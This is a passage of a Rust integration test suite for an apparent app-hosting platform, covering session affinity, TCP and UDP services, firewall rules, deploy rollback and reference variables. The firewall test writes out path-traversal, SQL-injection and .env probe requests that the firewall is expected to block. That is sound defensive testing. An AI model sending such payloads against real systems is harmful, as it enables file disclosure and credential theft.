            Ok(Some(Ok(Message::Binary(b)))) => got.extend_from_slice(&b),
            other => panic!("{other:?}"),
        }
    }
    assert_eq!(got, b"debugger hello");
    assert!(w.fake.dialed.lock().iter().any(|(_, p)| *p == 9229));
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"public": true}}))).await;
    assert_eq!(visit(&w, &h, "/").await.0, StatusCode::OK);
}

/// Affinity keeps a visitor on the instance their cookie names while it's up (the app never sees
/// the cookie); when it's gone they go elsewhere and the cookie follows.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn affinity_keeps_a_visitor_on_one_instance() {
    let w = world().await;
    let (svc, _) = image_service(&w, "sessions", json!({"port": 80, "min_instances": 2, "max_instances": 2, "affinity": true})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let h = host(&svc["environments"][0]["url"]);
    let live = w.apps.live(&id, "production");
    // Running as roll sees them (its phase follows the runtime's a moment later).
    let base = format!("/v1/apps/services/{id}/environments/production");
    let running = || async {
        let (_, e) = call(&w.api, "GET", &base, None).await;
        e["instances"].as_array().unwrap().iter().filter(|i| i["state"] == "running").map(|i| i["id"].as_str().unwrap().to_string()).collect::<Vec<_>>()
    };
    for _ in 0..100 {
        live.tick().await;
        if running().await.len() == 2 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let mut up = running().await;
    up.sort();
    assert_eq!(up.len(), 2, "{:?}", w.fake.instances(&id));
    let get = |cookie: Option<String>| {
        let mut b = Request::builder().uri("/").header("host", h.as_str());
        if let Some(c) = cookie {
            b = b.header("cookie", format!("theme=dark; roll_instance={c}"));
        }
        let (public, req) = (w.public.clone(), b.body(Body::empty()).unwrap());
        async move {
            let r = public.oneshot(req).await.unwrap();
            let set = r.headers().get("set-cookie").map(|v| v.to_str().unwrap().to_string());
            let body: Value = serde_json::from_slice(&r.into_body().collect().await.unwrap().to_bytes()).unwrap();
            (body["instance"].as_str().unwrap_or("").to_string(), body["cookie"].as_str().unwrap_or("").to_string(), set)
        }
    };
    // Pointed at the second instance, it stays there.
    let second = up[1].clone();
    let key = apps_control::live::affinity_key(&second);
    for _ in 0..4 {
        let (inst, cookie, set) = get(Some(key.clone())).await;
        assert_eq!((inst.as_str(), cookie.as_str(), set), (second.as_str(), "theme=dark", None), "kept, and the app sees only its own cookies");
    }
    // Gone: another answers, and the cookie follows it.
    w.fake.crash(&second);
    live.tick().await;
    let (inst, _, set) = get(Some(key)).await;
    assert_ne!(inst, second);
    assert!(set.is_some_and(|s| s.starts_with(&format!("roll_instance={};", apps_control::live::affinity_key(&inst)))), "the cookie follows the instance that answered");
}

/// A TCP service answers each environment on a port of its own, woken and spliced per
/// connection (its HTTP names don't serve it); a TCP service has no HTTP settings.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_tcp_service_answers_on_its_own_port() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let ufree = std::net::UdpSocket::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    let w = world_with(|c| {
        c.tcp_ports = Some((free, free));
        c.udp_ports = Some((ufree, ufree));
        c.tcp_host = "127.0.0.1".into();
    })
    .await;
    let (st, e) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "bad", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "tcp": true, "health_path": "/"} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    let (svc, _) = image_service(&w, "mqtt", json!({"port": 80, "tcp": true})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    tokio::spawn(w.apps.clone().serve_tcp_ports("127.0.0.1".parse().unwrap()));
    let env = get_until(&w.api, &format!("/v1/apps/services/{id}/environments/production"), |e| e["tcp"].is_string()).await;
    assert_eq!(env["tcp"], format!("127.0.0.1:{free}"), "{env}");
    let mut conn = None;
    for _ in 0..100 {
        if let Ok(c) = tokio::net::TcpStream::connect(("127.0.0.1", free)).await {
            conn = Some(c);
            break;
        }
        tokio::time::sleep(Duration::from_millis(30)).await;
    }
    let mut conn = conn.expect("its port listens");
    conn.write_all(b"GET /raw HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n").await.unwrap();
    let mut got = String::new();
    conn.read_to_string(&mut got).await.unwrap();
    assert!(got.starts_with("HTTP/1.1 200") && got.contains(r#""path":"/raw""#), "spliced to the app: {got}");
    assert_eq!(visit(&w, &host(&svc["environments"][0]["url"]), "/").await.0, StatusCode::NOT_FOUND, "not over HTTP");
    // Its rate limit counts connections per client: past the burst, closed at once.
    call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(json!({"rate_limit": {"per_minute": 1, "burst": 1}}))).await;
    let mut once = tokio::net::TcpStream::connect(("127.0.0.1", free)).await.unwrap();
    once.write_all(b"GET /a HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n").await.unwrap();
    let mut a = String::new();
    once.read_to_string(&mut a).await.unwrap();
    assert!(a.starts_with("HTTP/1.1 200"), "the first: {a}");
    let mut twice = tokio::net::TcpStream::connect(("127.0.0.1", free)).await.unwrap();
    let _ = twice.write_all(b"GET /b HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n").await;
    let mut b = String::new();
    let _ = twice.read_to_string(&mut b).await;
    assert!(b.is_empty(), "the second is closed: {b}");
    call(&w.api, "PUT", &format!("/v1/apps/services/{id}/environments/production"), Some(json!({"rate_limit": null}))).await;
    // Its uptime checks connect to its port (Fly's TCP checks), past its rate limit and allow
    // list as an HTTP check is past its gates.
    let base = format!("/v1/apps/services/{id}/environments/production");
    for bad in [json!([{"name": "home", "path": "/"}]), json!([{"name": "port", "tcp": true, "path": "/"}]), json!([{"name": "port", "tcp": true, "status": 200}])] {
        assert_eq!(call(&w.api, "PUT", &base, Some(json!({"checks": bad}))).await.0, StatusCode::BAD_REQUEST, "{bad}");
    }
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"checks": [{"name": "port", "tcp": true}], "allow_ips": ["10.9.9.9/32"]}))).await;
    assert_eq!((st, env["checks"][0]["tcp"].as_bool()), (StatusCode::OK, Some(true)), "{env}");
    let t0 = code_sql::now_ms() + 3_600_000;
    let pass = |n: i64| {
        let (w, base) = (&w, base.clone());
        async move {
            w.apps.cron_pass(t0 + n * 61_000).await;
            let mut env = Value::Null;
            for _ in 0..300 {
                env = call(&w.api, "GET", &base, None).await.1;
                if env["check_states"][0]["last_at"].as_i64() == Some(t0 + n * 61_000) {
                    return env["check_states"][0].clone();
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
            panic!("pass {n} never came back: {env}");
        }
    };
    let up = pass(0).await;
    assert_eq!((up["up"].as_bool(), up["error"].clone()), (Some(true), Value::Null), "{up}");
    call(&w.api, "PUT", &base, Some(json!({"checks": null, "allow_ips": null}))).await;
    // Private, it has no public port (TCP carries no token): the private network reaches it.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"public": false}}))).await;
    assert!(call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await.1["tcp"].is_null());
    assert!(w.apps.tcp_endpoints().await.unwrap().is_empty());
    // A UDP service (`run.udp`, Fly's) has a UDP port of its own, a client's first datagram
    // waking an instance and its answer coming back from that port; it isn't a TCP one too.
    let bad = json!({ "project": w.project, "name": "bad", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "udp": true, "tcp": true} });
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(bad)).await.0, StatusCode::BAD_REQUEST);
    let (game, _) = image_service(&w, "game", json!({"port": 7777, "udp": true})).await;
    let gid = game["id"].as_str().unwrap().to_string();
    w.apps.live(&gid, "production").sleep().await;
    tokio::spawn(w.apps.clone().serve_udp_ports("127.0.0.1".parse().unwrap()));
    let env = get_until(&w.api, &format!("/v1/apps/services/{gid}/environments/production"), |e| e["udp"].is_string()).await;
    assert_eq!(env["udp"], format!("127.0.0.1:{ufree}"), "{env}");
    let client = tokio::net::UdpSocket::bind("127.0.0.1:0").await.unwrap();
    client.connect(("127.0.0.1", ufree)).await.unwrap();
    let mut buf = [0u8; 512];
    let mut got = None;
    // Sent until it's answered: the port is bound a moment after its address shows (until then
    // a send is refused at once, so the wait is by the clock, not by tries).
    let until = Instant::now() + Duration::from_secs(30);
    while Instant::now() < until {
        let _ = client.send(b"ping").await;
        match tokio::time::timeout(Duration::from_millis(50), client.recv(&mut buf)).await {
            Ok(Ok(n)) => {
                got = Some(String::from_utf8_lossy(&buf[..n]).into_owned());
                break;
            }
            Ok(Err(_)) => tokio::time::sleep(Duration::from_millis(50)).await,
            Err(_) => {}
        }
    }
    let got = got.expect("an answer");
    assert!(got.starts_with("roll-apps-") && got.ends_with(" ping"), "{got}");
}


/// Firewall rules: the first that matches a request decides (allow or deny), on its path (one
/// an app would read the same way included), methods and user agent, before anything wakes; an
/// allow list and a rate limit decide before that too.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn firewall_rules_decide_in_order() {
    let w = world().await;
    let (svc, _) = image_service(&w, "shop", json!({"port": 80})).await;
    let base = format!("/v1/apps/services/{}/environments/production", svc["id"].as_str().unwrap());
    let h = host(&call(&w.api, "GET", &base, None).await.1["url"]);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny"}]}))).await.0, StatusCode::BAD_REQUEST, "a rule matches on something");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "path": "/a*b"}]}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "path": "/é"}]}))).await.0, StatusCode::OK, "a path ending in a wide character");
    let rules = json!([
        {"action": "allow", "path": "/admin/health"},
        {"action": "deny", "path": "/admin/*"},
        {"action": "deny", "methods": ["delete"]},
        {"action": "deny", "path": "/report", "methods": ["GET"]},
        {"action": "deny", "user_agent": "BadBot"},
    ]);
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"firewall": rules}))).await;
    assert_eq!((st, env["firewall"][2]["methods"].clone()), (StatusCode::OK, json!(["DELETE"])), "{env}");
    let req = |method: &str, path: &str, ua: &str| {
        let r = Request::builder().method(method).uri(path).header("host", h.as_str()).header("user-agent", ua).body(Body::empty()).unwrap();
        let public = w.public.clone();
        async move { public.oneshot(r).await.unwrap().status() }
    };
    assert_eq!(req("GET", "/admin/health", "curl").await, StatusCode::OK, "the first match lets it in");
    assert_eq!(req("GET", "/admin/users", "curl").await, StatusCode::FORBIDDEN);
    assert_eq!(req("GET", "/%61dmin/users", "curl").await, StatusCode::FORBIDDEN, "as the app would read it");
    assert_eq!(req("GET", "/x/../admin/users", "curl").await, StatusCode::FORBIDDEN);
    assert_eq!(req("GET", "/admin", "curl").await, StatusCode::FORBIDDEN, "a prefix rule takes the bare path");
    assert_eq!(req("GET", "/ADMIN/users", "curl").await, StatusCode::FORBIDDEN, "any case");
    assert_eq!(req("GET", "/admin;jsessionid=1/users", "curl").await, StatusCode::FORBIDDEN, "path parameters");
    assert_eq!(req("GET", "/admin/health/", "curl").await, StatusCode::OK, "a trailing slash is the same path");
    assert_eq!(req("DELETE", "/cart", "curl").await, StatusCode::FORBIDDEN);
    assert_eq!(req("HEAD", "/report", "curl").await, StatusCode::FORBIDDEN, "HEAD is a GET");
    assert_eq!(req("GET", "/", "Mozilla badbot/2").await, StatusCode::FORBIDDEN);
    assert_eq!(req("GET", "/", "Mozilla").await, StatusCode::OK, "nothing matching lets it in");
    // One abusive network, a bot's header, a cookie's value and a query parameter (Vercel's custom rules).
    let rules = json!([
        {"action": "deny", "ips": ["203.0.113.9/24", "2001:db8::1"]},
        {"action": "deny", "header": {"name": "X-Scanner"}},
        {"action": "deny", "cookie": {"name": "role", "contains": "Intruder"}},
        {"action": "deny", "query": {"name": "debug"}, "path": "/api/*"},
    ]);
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"firewall": rules}))).await;
    assert_eq!((st, &env["firewall"][0]["ips"]), (StatusCode::OK, &json!(["203.0.113.0/24", "2001:db8::1/128"])), "kept canonical: {env}");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "ips": ["not-an-ip"]}]}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "header": {"name": "a b"}}]}))).await.0, StatusCode::BAD_REQUEST);
    let ask = |from: &str, path: &str, headers: &[(&str, &str)]| {
        let mut r = Request::builder().uri(path).header("host", h.as_str());
        for (k, v) in headers {
            r = r.header(*k, *v);
        }
        let mut r = r.body(Body::empty()).unwrap();
        r.extensions_mut().insert(axum::extract::ConnectInfo(from.parse::<std::net::SocketAddr>().unwrap()));
        let public = w.public.clone();
        async move { public.oneshot(r).await.unwrap().status() }
    };
    assert_eq!(ask("203.0.113.77:5000", "/", &[]).await, StatusCode::FORBIDDEN, "its network");
    assert_eq!(ask("[2001:db8::1]:5000", "/", &[]).await, StatusCode::FORBIDDEN);
    assert_eq!(ask("198.51.100.1:5000", "/", &[]).await, StatusCode::OK, "another address");
    assert_eq!(ask("198.51.100.1:5000", "/", &[("x-scanner", "1")]).await, StatusCode::FORBIDDEN, "the header, any case");
    assert_eq!(ask("198.51.100.1:5000", "/", &[("cookie", "a=1; role=intruder-x")]).await, StatusCode::FORBIDDEN, "a cookie holding it");
    assert_eq!(ask("198.51.100.1:5000", "/", &[("cookie", "a=1; role=admin")]).await, StatusCode::OK);
    assert_eq!(ask("198.51.100.1:5000", "/api/items?debug", &[]).await, StatusCode::FORBIDDEN, "the parameter, on its path");
    assert_eq!(ask("198.51.100.1:5000", "/items?debug", &[]).await, StatusCode::OK, "every field must match");
    // A challenge: a browser that worked out the page's proof gets in, nothing else does.
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "challenge", "path": "/*"}]}))).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    let page = w.public.clone().oneshot(Request::builder().uri("/shop?x=1").header("host", h.as_str()).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(page.status(), StatusCode::FORBIDDEN);
    let html = String::from_utf8(page.into_body().collect().await.unwrap().to_bytes().to_vec()).unwrap();
    let seed = html.split("const seed=\"").nth(1).and_then(|r| r.split('"').next()).unwrap_or_else(|| panic!("{html}")).to_string();
    assert!(html.contains("\"/shop?x=1\""), "it goes back where it was asked: {html}");
    use sha2::Digest;
    let ok = |n: &u64| sha2::Sha256::digest(format!("{seed}:{n}").as_bytes()).iter().take(3).fold((0u32, true), |(z, go), b| if !go { (z, false) } else if *b == 0 { (z + 8, true) } else { (z + b.leading_zeros(), false) }).0 >= apps_control::challenge::BITS;
    let nonce = (0u64..).find(ok).unwrap();
    let answer = |nonce: u64| Request::builder().method("POST").uri(apps_control::challenge::PATH).header("host", h.as_str()).header("content-type", "application/x-www-form-urlencoded").body(Body::from(format!("seed={seed}&nonce={nonce}"))).unwrap();
    assert_eq!(w.public.clone().oneshot(answer(nonce + 1)).await.unwrap().status(), StatusCode::FORBIDDEN, "a wrong answer");
    let passed = w.public.clone().oneshot(answer(nonce)).await.unwrap();
    assert_eq!(passed.status(), StatusCode::NO_CONTENT);
    let cookie = passed.headers()["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    let with = w.public.clone().oneshot(Request::builder().uri("/shop").header("host", h.as_str()).header("cookie", &cookie).body(Body::empty()).unwrap()).await.unwrap();
    assert_eq!(with.status(), StatusCode::OK, "in with its pass");
    let seen: Value = serde_json::from_slice(&with.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert!(!seen["cookie"].as_str().unwrap_or("").contains("roll_pass_"), "the pass is roll's: {seen}");
    // A limit rule: its own rate a client, the rest of the site untouched.
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "limit", "path": "/login", "per_minute": 1, "burst": 2}]}))).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    let mut got = Vec::new();
    for _ in 0..3 {
        got.push(req("GET", "/login", "curl").await);
    }
    assert_eq!(got, [StatusCode::OK, StatusCode::OK, StatusCode::TOO_MANY_REQUESTS], "its burst through, the next held");
    assert_eq!(req("GET", "/", "curl").await, StatusCode::OK, "other paths aren't limited");
    // Keyed by an API key's header: two clients behind one address each get their own rate.
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "limit", "path": "/api/*", "per_minute": 1, "burst": 1, "key": "header:X-Api-Key"}]}))).await;
    assert_eq!((st, e["firewall"][0]["key"].as_str()), (StatusCode::OK, Some("header:x-api-key")), "{e}");
    let keyed = |k: &'static str| {
        let (public, h) = (w.public.clone(), h.clone());
        async move { public.oneshot(Request::get("/api/orders").header("host", h.as_str()).header("x-api-key", k).body(Body::empty()).unwrap()).await.unwrap().status() }
    };
    assert_eq!((keyed("ka").await, keyed("ka").await, keyed("kb").await), (StatusCode::OK, StatusCode::TOO_MANY_REQUESTS, StatusCode::OK), "each key its own bucket");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "path": "/x", "key": "ip"}]}))).await.0, StatusCode::BAD_REQUEST, "a key is a limit's");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "limit", "path": "/x"}]}))).await.0, StatusCode::BAD_REQUEST, "a limit says its rate");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "path": "/x", "per_minute": 5}]}))).await.0, StatusCode::BAD_REQUEST);
    // Managed lists: AI crawlers kept out, and a crawler claiming Googlebot's name checked by
    // Google's DNS both ways; the real one passes a challenge.
    w.dns.add("1.66.249.66.in-addr.arpa", "PTR", "crawl-66-249-66-1.googlebot.com.");
    w.dns.add("crawl-66-249-66-1.googlebot.com", "A", "66.249.66.1");
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "bots": ["robots"]}]}))).await.0, StatusCode::BAD_REQUEST);
    let (st, e) = call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "bots": ["spoofed", "ai"]}]}))).await;
    assert_eq!((st, &e["firewall"][0]["bots"]), (StatusCode::OK, &json!(["ai", "spoofed"])), "{e}");
    let gb = [("user-agent", "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)")];
    assert_eq!(ask("198.51.100.1:5000", "/", &[("user-agent", "Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)")]).await, StatusCode::FORBIDDEN, "an AI crawler");
    assert_eq!(ask("198.51.100.1:5000", "/", &gb).await, StatusCode::FORBIDDEN, "Googlebot's name from elsewhere");
    assert_eq!(ask("66.249.66.1:5000", "/", &gb).await, StatusCode::OK, "Googlebot from Google");
    assert_eq!(ask("198.51.100.1:5000", "/", &[("user-agent", "Mozilla/5.0 (Macintosh) Safari/605.1.15")]).await, StatusCode::OK, "a browser");
    call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "challenge", "path": "/*"}]}))).await;
    assert_eq!(ask("66.249.66.1:5000", "/", &gb).await, StatusCode::OK, "a verified crawler passes a challenge");
    assert_eq!(ask("66.249.66.1:5000", "/", &[("user-agent", "Mozilla/5.0 (compatible; Amazonbot/0.1)")]).await, StatusCode::FORBIDDEN, "an AI crawler gets the page");
    assert_eq!(ask("198.51.100.1:5000", "/", &gb).await, StatusCode::FORBIDDEN, "a claimed one gets the page");
    // Managed attack patterns, in any encoding; an ordinary request goes on.
    call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "attacks": ["traversal", "sqli", "scanners"]}]}))).await;
    assert_eq!(req("GET", "/download?file=%252e%252e%252fetc%252fpasswd", "curl").await, StatusCode::FORBIDDEN, "double-encoded ../");
    assert_eq!(req("GET", "/items?id=1%27%20UNION%20SELECT%20password", "curl").await, StatusCode::FORBIDDEN);
    assert_eq!(req("GET", "/.env", "curl").await, StatusCode::FORBIDDEN);
    assert_eq!(req("GET", "/items?id=12&sort=name", "curl").await, StatusCode::OK);
    // A rule tried before it blocks: `log` counts and goes on; each rule's last 24 hours.
    call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "log", "path": "/wp-*"}, {"action": "deny", "path": "/wp-admin/*"}]}))).await;
    assert_eq!(req("GET", "/wp-login.php", "curl").await, StatusCode::OK, "logged, let in");
    assert_eq!(req("GET", "/wp-admin/x", "curl").await, StatusCode::FORBIDDEN, "logged, then the next rule decides");
    assert_eq!(call(&w.api, "GET", &base, None).await.1["firewall_hits"], json!([2, 1]));
    call(&w.api, "PUT", &base, Some(json!({"firewall": [{"action": "deny", "path": "/wp-admin/*"}, {"action": "log", "path": "/wp-*"}]}))).await;
    assert_eq!(call(&w.api, "GET", &base, None).await.1["firewall_hits"], json!([1, 2]), "a moved rule keeps its count");
    call(&w.api, "PUT", &base, Some(json!({"firewall": null}))).await;
    assert_eq!(req("GET", "/admin/users", "curl").await, StatusCode::OK);
    // An allow list lets only its networks in (from the address the fleet vouches for); no
    // address, no entry.
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"allow_ips": ["10.0.0.0/33"]}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"allow_ips": ["10.0.0.0/8"]}))).await.0, StatusCode::OK);
    assert_eq!(ask("10.9.9.9:5000", "/", &[]).await, StatusCode::OK);
    assert_eq!(ask("[::ffff:10.0.0.5]:5000", "/", &[]).await, StatusCode::OK, "an IPv4 client over IPv6");
    assert_eq!(ask("198.51.100.1:5000", "/", &[]).await, StatusCode::FORBIDDEN);
    assert_eq!(req("GET", "/", "curl").await, StatusCode::FORBIDDEN, "no address: no entry");
    call(&w.api, "PUT", &base, Some(json!({"allow_ips": null}))).await;
    // A rate limit: each client its burst, then its rate, told when to come back.
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"rate_limit": {"per_minute": 0}}))).await.0, StatusCode::BAD_REQUEST);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"rate_limit": {"per_minute": 60, "burst": 2}}))).await.0, StatusCode::OK);
    let from = |addr: &'static str| {
        let mut r = Request::builder().uri("/").header("host", h.as_str()).body(Body::empty()).unwrap();
        r.extensions_mut().insert(axum::extract::ConnectInfo(addr.parse::<std::net::SocketAddr>().unwrap()));
        let public = w.public.clone();
        async move {
            let r = public.oneshot(r).await.unwrap();
            (r.status(), r.headers().get("retry-after").map(|v| v.to_str().unwrap().to_string()))
        }
    };
    assert_eq!(from("10.0.0.1:1").await.0, StatusCode::OK);
    assert_eq!(from("10.0.0.1:2").await.0, StatusCode::OK);
    assert_eq!(from("10.0.0.1:3").await, (StatusCode::TOO_MANY_REQUESTS, Some("1".into())), "a token a second");
    assert_eq!(from("10.0.0.2:1").await.0, StatusCode::OK, "another client has its own");
}

/// What the next deploy changes: the environment's own variables by name (never a value) and
/// the run settings that differ from the live deployment's.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn pending_changes_say_what_the_next_deploy_does() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "api", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80}, "variables": {"MODE": "old", "GONE": "x"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let base = format!("/v1/apps/services/{id}/environments/production");
    assert_eq!(call(&w.api, "GET", &format!("{base}/pending"), None).await.1, json!({"variables": {"added": [], "removed": [], "changed": []}, "run": [], "secrets": null}));
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"MODE": "new-secret-value", "ADDED": "1"}, "unset": ["GONE"]}))).await;
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"memory_mb": 1024}}))).await;
    let (_, p) = call(&w.api, "GET", &format!("{base}/pending"), None).await;
    assert_eq!(p, json!({"variables": {"added": ["ADDED"], "removed": ["GONE"], "changed": ["MODE"]}, "run": ["memory_mb"], "secrets": null}));
    assert!(!p.to_string().contains("new-secret-value"), "names only");
    // A redeploy says what it puts live (Heroku's "Set MODE config vars"), names only.
    let (_, d) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    assert!(d["message"].as_str().is_some_and(|m| m.contains("MODE") && !m.contains("new-secret-value")), "{d}");
}


/// `run.rollback_on_crash`: a deployment that crash-loops soon after going live is replaced by
/// the one before it (its image, no build), and the rollback isn't rolled back in turn.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deployment_that_crash_loops_is_rolled_back() {
    let w = world_with(|c| c.live.restart_backoff = Duration::from_millis(5)).await;
    let (svc, d1) = image_service(&w, "jobs", json!({"type": "worker", "rollback_on_crash": true})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, r) = call(&w.api, "POST", &format!("{base}/redeploy"), Some(json!({}))).await;
    let d2 = settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    assert_eq!(d2["status"], "active", "{d2}");
    let live = w.apps.live(&id, "production");
    let running = |w: &World| w.fake.instances(&id).into_iter().filter(|(_, dep, st)| *st == FakeState::Running && *dep == d2["id"].as_str().unwrap()).map(|(n, _, _)| n).collect::<Vec<_>>();
    for _ in 0..3 {
        let mut up = running(&w);
        for _ in 0..200 {
            if !up.is_empty() {
                break;
            }
            live.tick().await;
            tokio::time::sleep(Duration::from_millis(10)).await;
            up = running(&w);
        }
        w.fake.crash(&up[0]);
        live.tick().await;
    }
    // The reaper notices the loop and rolls back.
    let env = get_until(&w.api, &base, |e| e["active"]["id"] != d2["id"] && e["active"]["id"].is_string()).await;
    let (_, now) = call(&w.api, "GET", &format!("{base}/deploys/{}", env["active"]["id"].as_str().unwrap()), None).await;
    assert_eq!((now["rollback_of"].as_str(), now["actor"].as_str()), (d1["id"].as_str(), Some("crash loop")), "{now}");
}

/// Reference variables: `${{ VAR }}` and `${{ service.VAR }}` are filled in at the deploy (the
/// listing shows the template, never the value); one that names no service is refused, and a
/// token needs reveal on the service it reads.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn reference_variables_are_filled_at_the_deploy() {
    let w = world().await;
    let (st, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 5432}, "variables": {"PASS": "s3cret"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{db}");
    let (st, _) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "bad", "source": {"kind": "image", "image": "nginx:1.27"}, "variables": {"X": "${{ nobody.Y }}"} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "no such service");
    let vars = json!({"DB_URL": "postgres://app:${{ db.PASS }}@${{ db.ROLL_PRIVATE_HOST }}:${{db.PORT}}/x", "SELF": "${{ ROLL_SERVICE }}-${{ MISSING }}", "FAKE_ECHO": "DB_URL,SELF"});
    let (st, api) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "api", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80}, "variables": vars }))).await;
    assert_eq!(st, StatusCode::CREATED, "{api}");
    let id = api["id"].as_str().unwrap().to_string();
    let d = settled(&w, &id, "production", api["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (_, body) = visit_deployment(&w, &host(&api["environments"][0]["url"]), d["id"].as_str().unwrap()).await;
    assert_eq!(body["vars"], json!({"DB_URL": "postgres://app:s3cret@db.production.internal:5432/x", "SELF": "api-"}), "{body}");
    let (_, listed) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/variables"), None).await;
    let db_url = listed["vars"].as_array().unwrap().iter().find(|v| v["name"] == "DB_URL").unwrap().clone();
    assert_eq!((db_url["source"].as_str(), db_url["reference"].as_str()), (Some("reference"), Some("postgres://app:${{ db.PASS }}@${{ db.ROLL_PRIVATE_HOST }}:${{db.PORT}}/x")));
    assert!(!listed.to_string().contains("s3cret"), "the listing never shows the value");
    let (_, log) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/logs?tail=50"), None).await;
    assert!(log.to_string().contains("SELF: MISSING"), "{log}");
    // A token that may write apps but not reveal db's values can't reference them.
    let scope: roll_auth::scope::Scope = serde_json::from_value(json!([{"product": "apps", "resources": "*", "actions": {"write": "allow", "read": "allow"}}])).unwrap();
    let grant = roll_auth::Grant { id: "tok_t".into(), name: "ci".into(), kind: roll_auth::GrantKind::Token, scope: Arc::new(scope), user: None, ask_otherwise: false, consented: false };
    let mut req = Request::builder()
        .method("PATCH")
        .uri(format!("/v1/apps/services/{id}/environments/production/variables"))
        .header("content-type", "application/json")
        .body(Body::from(json!({"set": {"STOLEN": "${{ db.PASS }}"}}).to_string()))
        .unwrap();
    // As rolld's gate sends an operator's token on: the grant, and the operator marker beside it.
    req.extensions_mut().insert(grant);
    req.extensions_mut().insert(roll_auth::Operator);
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::FORBIDDEN);
    // Sealed (Railway's): run with, never shown again, nor through a reference; a new value
    // stays sealed, and so does a copy into another environment.
    let db_vars = format!("/v1/apps/services/{}/environments/production/variables", db["id"].as_str().unwrap());
    assert_eq!(call(&w.api, "PATCH", &db_vars, Some(json!({"seal": ["NOPE"]}))).await.0, StatusCode::BAD_REQUEST);
